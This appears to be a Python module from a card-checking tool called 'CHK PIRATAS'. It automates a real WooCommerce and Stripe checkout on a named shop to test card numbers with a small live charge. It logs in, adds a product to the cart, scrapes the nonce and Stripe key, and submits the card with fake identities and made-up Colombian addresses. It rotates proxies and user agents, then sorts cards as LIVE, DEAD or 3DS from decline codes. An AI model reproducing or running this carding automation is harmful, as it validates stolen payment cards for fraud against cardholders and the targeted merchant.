"""
Gate Stripe 1.50$ — CHK PIRATAS
Sitio: buyshazam.com
Flujo:
  1. GET  /my-account/                     → nonce de login
  2. POST /my-account/                     → iniciar sesión WooCommerce
  3. GET  /product/instagram-followers/    → navegar al producto (cookies)
  4. POST /product/instagram-followers/    → agregar al carrito (multipart)
  5. GET  /checkout/                       → nonce de checkout + PK Stripe
  6. POST api.stripe.com/v1/payment_methods → crear PaymentMethod (pm_xxx)
  7. POST /?wc-ajax=checkout               → compra real (~$1.50 USD)
"""
import asyncio
import json
import re
import random
import time
import uuid

import requests
from bs4 import BeautifulSoup

from app.core.config import settings
from app.core.logging import get_logger
from app.modules.gates.base import BaseGate, CheckResult
from app.utils.fakeid import generate_fake_identity

logger = get_logger("gates.stripe_se")

# ── Constantes del sitio ──────────────────────────────────────────────────────
SITE_BASE    = "https://buyshazam.com"
LOGIN_URL    = f"{SITE_BASE}/my-account/"
PRODUCT_URL  = f"{SITE_BASE}/product/instagram-followers/"
CHECKOUT_URL = f"{SITE_BASE}/checkout/"
WC_AJAX_URL  = f"{SITE_BASE}/?wc-ajax=checkout"
STRIPE_PM_URL = "https://api.stripe.com/v1/payment_methods"

PRODUCT_ID = "14135"

# PK estática del merchant (respaldo si no se extrae del HTML)
STRIPE_PK_FALLBACK = "pk_live_51JUw0eCELCJaLCJgwpBrtaZ9VeLeHbfWzL59v6RIezOXU5Y7uLBDXmtuN4k9PTPh84xJSWEpRzYIktw0mFDOD1kp00S63DKna9"

SEC_CH_UA = '"Not(A:Brand";v="8", "Chromium";v="144", "Google Chrome";v="144"'

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
]

# Datos de billing Colombia para el checkout
CO_BILLING = [
    {"city": "Bogotá",       "state": "DC",  "postcode": "110111", "address": "Calle 72 #10-34",    "phone": "3001234567"},
    {"city": "Medellín",     "state": "ANT", "postcode": "050021", "address": "Carrera 43A #1-50",  "phone": "3112345678"},
    {"city": "Cali",         "state": "VAC", "postcode": "760041", "address": "Calle 5 #38-25",     "phone": "3156789012"},
    {"city": "Barranquilla", "state": "ATL", "postcode": "080001", "address": "Carrera 54 #72-80",  "phone": "3001112233"},
    {"city": "Bucaramanga",  "state": "SAN", "postcode": "680001", "address": "Calle 35 #12-60",    "phone": "3178889900"},
    {"city": "Cartagena",    "state": "BOL", "postcode": "130001", "address": "Avenida Pedro Vélez 7-65", "phone": "3023344556"},
]


# ── Helpers ───────────────────────────────────────────────────────────────────

def _gen_guid() -> str:
    return str(uuid.uuid4()).replace("-", "") + str(random.randint(100000, 999999))


def _gen_session_id() -> str:
    return str(uuid.uuid4())


def _nav_headers(ua: str, referer: str, extra: dict | None = None) -> dict:
    h = {
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,"
                  "image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
        "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
        "cache-control": "max-age=0",
        "priority": "u=0, i",
        "sec-ch-ua": SEC_CH_UA,
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "document",
        "sec-fetch-mode": "navigate",
        "sec-fetch-site": "same-origin",
        "sec-fetch-user": "?1",
        "upgrade-insecure-requests": "1",
        "user-agent": ua,
        "referer": referer,
    }
    if extra:
        h.update(extra)
    return h


def _extract_input(html: str, name: str) -> str | None:
    """Extrae el value de un input hidden por su name/id."""
    soup = BeautifulSoup(html, "html.parser")
    el = soup.find("input", {"name": name}) or soup.find("input", {"id": name})
    if el and el.get("value"):
        return el["value"]
    # Fallback regex
    m = re.search(
        rf'name=["\']?{re.escape(name)}["\']?[^>]*value=["\']([^"\']+)["\']',
        html,
    ) or re.search(
        rf'value=["\']([^"\']+)["\'][^>]*name=["\']?{re.escape(name)}["\']?',
        html,
    )
    return m.group(1) if m else None


def _extract_stripe_pk(html: str) -> str | None:
    for pattern in [
        r'"key"\s*:\s*"(pk_live_[^"]+)"',
        r"'key'\s*:\s*'(pk_live_[^']+)'",
        r'"publishableKey"\s*:\s*"(pk_live_[^"]+)"',
        r'data-publishable-key=["\'](pk_live_[^"\']+)["\']',
    ]:
        m = re.search(pattern, html)
        if m:
            return m.group(1)
    return None


def _extract_checkout_nonce(html: str) -> str | None:
    # 1. JSON de wc_stripe_upe_params
    m = re.search(r'var wc_stripe_upe_params\s*=\s*({.*?});', html, re.DOTALL)
    if m:
        try:
            data = json.loads(m.group(1))
            nonce = data.get("createPaymentIntentNonce") or data.get("createAndConfirmSetupIntentNonce")
            if nonce:
                return nonce
        except (json.JSONDecodeError, KeyError):
            pass
    # 2. Campo hidden del form
    for pattern in [
        r'name=["\']woocommerce-process-checkout-nonce["\'][^>]*value=["\']([^"\']+)["\']',
        r'value=["\']([^"\']+)["\'][^>]*name=["\']woocommerce-process-checkout-nonce["\']',
        r'"woocommerce-process-checkout-nonce"\s*:\s*"([^"]+)"',
    ]:
        m = re.search(pattern, html)
        if m:
            return m.group(1)
    return None


def _parse_wc_response(resp_json: dict) -> tuple[str, str]:
    """
    result == 'success' → LIVE
    result == 'failure' → parsear mensaje
    """
    if resp_json.get("result") == "success":
        return "LIVE", "Charged — Order placed successfully."

    raw_msg = resp_json.get("messages", "")
    clean = re.sub(r'<[^>]+>', '', raw_msg).strip()
    clean = re.sub(r'\s+', ' ', clean).strip()
    clean = re.sub(r'^There was an error processing the payment:\s*', '', clean, flags=re.I)
    if not clean:
        clean = "Declined"

    lower = clean.lower()

    LIVE_SIGNALS = [
        "insufficient funds",
        "card velocity exceeded", "withdrawal count limit exceeded",
        "transaction not allowed", "activity limit exceeded",
        "incorrect cvc", "incorrect_cvc", "security code is incorrect",
    ]
    for sig in LIVE_SIGNALS:
        if sig in lower:
            return "LIVE", clean

    if any(x in lower for x in ["authentication", "3d secure", "requires_action"]):
        return "3DS", clean

    return "DEAD", clean


# ── Función síncrona principal ────────────────────────────────────────────────

def _sync_check(cc: str, month: str, year: str, cvv: str) -> CheckResult:
    gate_name = "Stripe 1.50$"

    from app.services.proxy_manager import proxy_manager
    session = requests.Session()
    _proxy  = proxy_manager.get_proxy() if proxy_manager.is_loaded else None
    if _proxy:
        session.proxies.update(_proxy.as_dict)

    ua      = random.choice(USER_AGENTS)
    billing = random.choice(CO_BILLING)
    identity = generate_fake_identity()
    first   = identity["first_name"]
    last    = identity["last_name"]
    email   = settings.BS_EMAIL          # email de la cuenta registrada en BS
    year_str = year[-2:] if len(year) == 4 else year

    try:
        # ── PASO 1: GET login → nonce ─────────────────────────────────────────
        logger.debug("[StripeSE] Paso 1: GET login page")
        r1 = session.get(
            LOGIN_URL,
            headers={**_nav_headers(ua, SITE_BASE), "sec-fetch-site": "none"},
            timeout=25,
        )
        r1.raise_for_status()

        login_nonce = _extract_input(r1.text, "woocommerce-login-nonce")
        wp_ref      = _extract_input(r1.text, "_wp_http_referer") or "/my-account/"

        if not login_nonce:
            return CheckResult(
                status="ERROR",
                message="No se pudo extraer nonce de login.",
                gate_name=gate_name, response_raw=r1.text[:300], cc_bin=cc[:6],
            )

        # ── PASO 2: POST login ────────────────────────────────────────────────
        logger.debug("[StripeSE] Paso 2: POST login")
        r2 = session.post(
            LOGIN_URL,
            headers={**_nav_headers(ua, LOGIN_URL), "content-type": "application/x-www-form-urlencoded",
                     "origin": SITE_BASE},
            data={
                "username":                   settings.BS_USERNAME,
                "password":                   settings.BS_PASSWORD,
                "woocommerce-login-nonce":    login_nonce,
                "_wp_http_referer":           wp_ref,
                "login":                      "Log in",
            },
            timeout=25,
        )

        # Verificar sesión — debe aparecer el username o "dashboard"
        if (settings.BS_USERNAME.lower() not in r2.text.lower()
                and "dashboard" not in r2.text.lower()
                and "my-account" not in r2.url):
            return CheckResult(
                status="ERROR",
                message="Login en BuyShazam falló.",
                gate_name=gate_name, response_raw=r2.text[:300], cc_bin=cc[:6],
            )

        # ── PASO 3: GET producto (cookies de carrito) ─────────────────────────
        logger.debug("[StripeSE] Paso 3: GET product page")
        session.get(
            PRODUCT_URL,
            headers=_nav_headers(ua, LOGIN_URL),
            timeout=20,
        )

        # ── PASO 4: POST → agregar al carrito (multipart) ────────────────────
        logger.debug("[StripeSE] Paso 4: Add to cart")
        r4 = session.post(
            PRODUCT_URL,
            headers={**_nav_headers(ua, PRODUCT_URL), "origin": SITE_BASE},
            files={
                "tm-epo-counter":          (None, "1"),
                "tcaddtocart":             (None, PRODUCT_ID),
                "tmcp_select_0_quantity":  (None, "300"),
                "tmcp_select_0":           (None, "Followers_0"),
                "tmcp_select_1":           (None, "Worldwide_0"),
                "tmcp_textfield_2":        (None, "https://www.instagram.com/chkpiratas_test/"),
                "tmcp_textfield_3":        (None, ""),
                "cpf_product_price":       (None, "0"),
                "tc_form_prefix":          (None, ""),
                "quantity":                (None, "1"),
                "add-to-cart":             (None, PRODUCT_ID),
            },
            allow_redirects=True,
            timeout=25,
        )

        # Verificar que el carrito tenga items — .get() evita CookieConflictError
        cart_ok = (
            session.cookies.get("woocommerce_cart_hash") is not None
            or session.cookies.get("woocommerce_items_in_cart") is not None
            or "cart" in r4.text.lower()
            or "added_to_cart" in r4.text.lower()
        )
        if not cart_ok:
            return CheckResult(
                status="ERROR",
                message="No se pudo agregar al carrito.",
                gate_name=gate_name, response_raw=r4.text[:300], cc_bin=cc[:6],
            )

        # ── PASO 5: GET checkout → nonce + PK ────────────────────────────────
        logger.debug("[StripeSE] Paso 5: GET checkout")
        r5 = session.get(
            CHECKOUT_URL,
            headers=_nav_headers(ua, PRODUCT_URL),
            timeout=25,
        )
        r5.raise_for_status()
        checkout_html = r5.text

        stripe_pk = _extract_stripe_pk(checkout_html) or STRIPE_PK_FALLBACK
        checkout_nonce = _extract_checkout_nonce(checkout_html)

        if not checkout_nonce:
            return CheckResult(
                status="ERROR",
                message="Nonce de checkout no encontrado.",
                gate_name=gate_name, response_raw=checkout_html[:400], cc_bin=cc[:6],
            )

        logger.debug(f"[StripeSE] PK={stripe_pk[:24]}... nonce={checkout_nonce[:8]}...")

        muid = session.cookies.get("__stripe_mid", _gen_guid())
        sid  = session.cookies.get("__stripe_sid", _gen_guid())

        # ── PASO 6: POST Stripe payment_methods ──────────────────────────────
        logger.debug("[StripeSE] Paso 6: POST payment_methods")
        r6 = requests.post(
            STRIPE_PM_URL,
            headers={
                "accept": "application/json",
                "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
                "content-type": "application/x-www-form-urlencoded",
                "origin": "https://js.stripe.com",
                "referer": "https://js.stripe.com/",
                "priority": "u=1, i",
                "sec-ch-ua": SEC_CH_UA,
                "sec-ch-ua-mobile": "?0",
                "sec-ch-ua-platform": '"Windows"',
                "sec-fetch-dest": "empty",
                "sec-fetch-mode": "cors",
                "sec-fetch-site": "same-site",
                "user-agent": ua,
            },
            data={
                "type": "card",
                "card[number]": cc,
                "card[cvc]": cvv,
                "card[exp_month]": month,
                "card[exp_year]": year_str,
                "billing_details[email]": email,
                "billing_details[address][country]": "CO",
                "allow_redisplay": "unspecified",
                "payment_user_agent": (
                    "stripe.js/4cf016df41; stripe-js-v3/4cf016df41; "
                    "payment-element; deferred-intent"
                ),
                "referrer": CHECKOUT_URL,
                "time_on_page": str(random.randint(40000, 180000)),
                "client_attribution_metadata[client_session_id]":                           _gen_session_id(),
                "client_attribution_metadata[merchant_integration_source]":                 "elements",
                "client_attribution_metadata[merchant_integration_subtype]":                "payment-element",
                "client_attribution_metadata[merchant_integration_version]":                "2021",
                "client_attribution_metadata[payment_intent_creation_flow]":                "deferred",
                "client_attribution_metadata[payment_method_selection_flow]":               "merchant_specified",
                "client_attribution_metadata[merchant_integration_additional_elements][0]": "payment",
                "guid": _gen_guid(),
                "muid": muid,
                "sid":  sid,
                "key":  stripe_pk,
                "_stripe_version": "2024-06-20",
            },
            timeout=25,
        )
        stripe_json = r6.json()

        if "error" in stripe_json:
            err        = stripe_json["error"]
            error_code = err.get("code", "unknown")
            error_msg  = err.get("message", "Stripe error")
            LIVE_CODES = {
                "insufficient_funds", "incorrect_cvc", "card_velocity_exceeded",
                "transaction_not_allowed",
                "card_not_supported", "currency_not_supported",
            }
            return CheckResult(
                status="LIVE" if error_code in LIVE_CODES else "DEAD",
                message=f"{error_code}: {error_msg}",
                gate_name=gate_name, response_raw=json.dumps(stripe_json),
                cc_bin=cc[:6], error_code=error_code,
            )

        pm_id = stripe_json.get("id")
        if not pm_id:
            return CheckResult(
                status="ERROR", message="Stripe no devolvió PaymentMethod ID.",
                gate_name=gate_name, response_raw=json.dumps(stripe_json), cc_bin=cc[:6],
            )
        logger.debug(f"[StripeSE] PM ID: {pm_id}")

        # ── PASO 7: POST WooCommerce Checkout ─────────────────────────────────
        logger.debug("[StripeSE] Paso 7: POST wc-ajax=checkout")
        r7 = session.post(
            WC_AJAX_URL,
            headers={
                "accept": "application/json, text/javascript, */*; q=0.01",
                "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
                "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
                "origin": SITE_BASE,
                "referer": CHECKOUT_URL,
                "priority": "u=1, i",
                "sec-ch-ua": SEC_CH_UA,
                "sec-ch-ua-mobile": "?0",
                "sec-ch-ua-platform": '"Windows"',
                "sec-fetch-dest": "empty",
                "sec-fetch-mode": "cors",
                "sec-fetch-site": "same-origin",
                "user-agent": ua,
                "x-requested-with": "XMLHttpRequest",
            },
            data={
                "billing_first_name": first,
                "billing_last_name":  last,
                "billing_company":    "",
                "billing_country":    "CO",
                "billing_address_1":  billing["address"],
                "billing_address_2":  "",
                "billing_city":       billing["city"],
                "billing_state":      billing["state"],
                "billing_postcode":   billing["postcode"],
                "billing_phone":      billing["phone"],
                "billing_email":      email,
                "order_comments":     "",
                "payment_method":                         "stripe",
                "wc-stripe-payment-method-upe":           "",
                "wc_stripe_selected_upe_payment_type":    "",
                "wc-stripe-is-deferred-intent":           "1",
                "woocommerce-process-checkout-nonce":     checkout_nonce,
                "_wp_http_referer":                       "/?wc-ajax=update_order_review",
                "wc-stripe-payment-method":               pm_id,
                # Atribución de orden
                "wc_order_attribution_source_type":  "typein",
                "wc_order_attribution_referrer":     "(none)",
                "wc_order_attribution_utm_source":   "(direct)",
                "wc_order_attribution_utm_medium":   "(none)",
                "wc_order_attribution_utm_campaign": "(none)",
            },
            timeout=30,
        )

        try:
            final_json = r7.json()
        except (json.JSONDecodeError, ValueError):
            return CheckResult(
                status="ERROR", message="Respuesta inesperada del checkout.",
                gate_name=gate_name, response_raw=r7.text[:300], cc_bin=cc[:6],
            )

        status, message = _parse_wc_response(final_json)
        return CheckResult(
            status=status,
            message=message,
            gate_name=gate_name,
            response_raw=json.dumps(final_json)[:400],
            cc_bin=cc[:6],
        )

    except requests.exceptions.Timeout:
        return CheckResult(status="ERROR", message="Connection timeout.",
                           gate_name=gate_name, response_raw="Timeout", cc_bin=cc[:6])
    except requests.exceptions.RequestException as e:
        return CheckResult(status="ERROR", message=f"Network error: {str(e)[:100]}",
                           gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6])
    except Exception as e:
        logger.exception(f"[StripeSE] Unexpected error: {e}")
        return CheckResult(status="ERROR", message=f"{type(e).__name__}: {str(e)[:80]}",
                           gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6])


# ── Clase del gate ────────────────────────────────────────────────────────────

class StripeSEGate(BaseGate):
    @property
    def name(self) -> str:
        return "Stripe 1.50$"

    @property
    def command(self) -> str:
        return "se"

    async def check(self, cc: str, month: str, year: str, cvv: str) -> CheckResult:
        return await asyncio.to_thread(_sync_check, cc, month, year, cvv)
